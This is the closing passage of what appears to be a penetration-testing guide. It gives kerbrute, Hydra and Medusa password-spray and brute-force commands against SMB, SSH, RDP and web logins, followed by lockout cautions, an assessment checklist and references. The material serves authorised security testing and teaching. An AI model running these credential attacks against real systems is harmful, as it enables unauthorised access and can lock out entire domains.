kerbrute passwordspray -d corp.local --dc <DC_IP> users.txt 'Spring2026!'

# Hydra examples (service-specific; tune threads and stop-on-success)
hydra -L users.txt -p 'Spring2026!' -f -t 4 smb://<TARGET_IP>
hydra -l admin -P passwords.txt -f -t 4 ssh://<TARGET_IP>
hydra -L users.txt -P passwords.txt -f -t 4 rdp://<TARGET_IP>
hydra -l admin -P passwords.txt <TARGET_IP> http-post-form \
  "/login:username=^USER^&password=^PASS^:F=Invalid credentials"

# Medusa equivalent
medusa -h <TARGET_IP> -U users.txt -P passwords.txt -M ssh -t 4 -f
```

Password sprays must respect MFA, smart-card/short-lived-token deployments, and account lockout. If the organization disables accounts after three failures, a 100-user × 10-password spray can lock out the entire domain. Track every attempt in the engagement log and pause immediately if lockouts or service instability appear.

---

## 12. Service Enumeration Lab & Assessment Checklist

1. Build a port → protocol → credential-risk → RCE-potential triage sheet before launching exploits.
2. Verify SMB signing, null/guest access, share permissions, SYSVOL GPP, and RPC exposure.
3. Check every database for default/weak auth, file privileges, impersonation, linked servers, and outbound SMB coercion.
4. Test Redis/MongoDB/Elasticsearch/Docker/Kubernetes/Jenkins only if in scope and avoid destructive operations.
5. Recover the domain password policy before any brute force or spray; log and throttle all attempts.
6. Record exact versions and evidence for every finding; correlate banners with documentation instead of assuming a CVE applies.
7. Recommend network segmentation, MFA/VPN for remote admin, least-privilege service accounts, protocol hardening, and egress filtering.

---

## References

- Microsoft Learn — [Overview of SMB Signing (`[MS-SMB2]`)](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-signing)
- Microsoft Security Bulletin — [MS14-025: Vulnerability in Group Policy Preferences](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2014/ms14-025)
- NetExec Documentation — [Official `nxc` Wiki](https://www.netexec.wiki/)
- MITRE ATT&CK — [T1135: Network Share Discovery](https://attack.mitre.org/techniques/T1135/) & [T1021: Remote Services](https://attack.mitre.org/techniques/T1021/)
- Microsoft Learn — [Remote Credential Guard (and Restricted Admin mode comparison)](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- Microsoft Learn — [xp_cmdshell (Transact-SQL)](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql)
- PostgreSQL Documentation — [COPY](https://www.postgresql.org/docs/current/sql-copy.html) and [Client Authentication](https://www.postgresql.org/docs/current/client-authentication.html)
- Redis Documentation — [Redis Security](https://redis.io/docs/latest/operate/oss_and_stack/management/security/)
- Kubernetes Documentation — [Security](https://kubernetes.io/docs/concepts/security/)
- Docker Documentation — [Protect the Docker daemon socket](https://docs.docker.com/engine/security/protect-access/)
- SSH RFCs — [RFC 4251](https://www.rfc-editor.org/rfc/rfc4251), [RFC 4252](https://www.rfc-editor.org/rfc/rfc4252), [RFC 4253](https://www.rfc-editor.org/rfc/rfc4253), [RFC 4254](https://www.rfc-editor.org/rfc/rfc4254)
- MITRE ATT&CK — [T1110: Brute Force](https://attack.mitre.org/techniques/T1110/) and [T1210: Exploitation of Remote Services](https://attack.mitre.org/techniques/T1210/)
